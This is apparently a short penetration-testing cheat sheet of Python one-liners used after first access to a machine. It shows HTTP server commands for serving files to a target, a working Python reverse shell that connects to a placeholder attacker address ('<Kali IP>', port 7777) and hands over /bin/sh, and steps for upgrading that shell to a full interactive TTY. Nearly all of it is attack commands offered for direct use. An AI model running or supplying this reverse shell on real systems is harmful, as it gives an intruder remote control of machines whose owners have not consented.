# Adamantly scripts
https://github.com/A1vinSmith/arbitrary-python

# http server
### Python2
`python -m SimpleHTTPServer 80` 80 is the default port
### Python3
`python3 -m http.server` the default is 8000

# Get a stable shell instead of phpbash
1. Another netcat listener for the below
```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<Kali IP>",7777));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```
2. However this shell still won’t do what we want it to, so we need to get full tty for an interactive shell.

```
python -c 'import pty; pty.spawn("/bin/bash")'
```
or
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

3. Optional if phase 2 not make the job done. Press CTRL+Z to put the shell in the background. Next, type this command in the same window: `stty raw -echo;fg`. This will bring your shell back to the foreground with a fully interactive experience.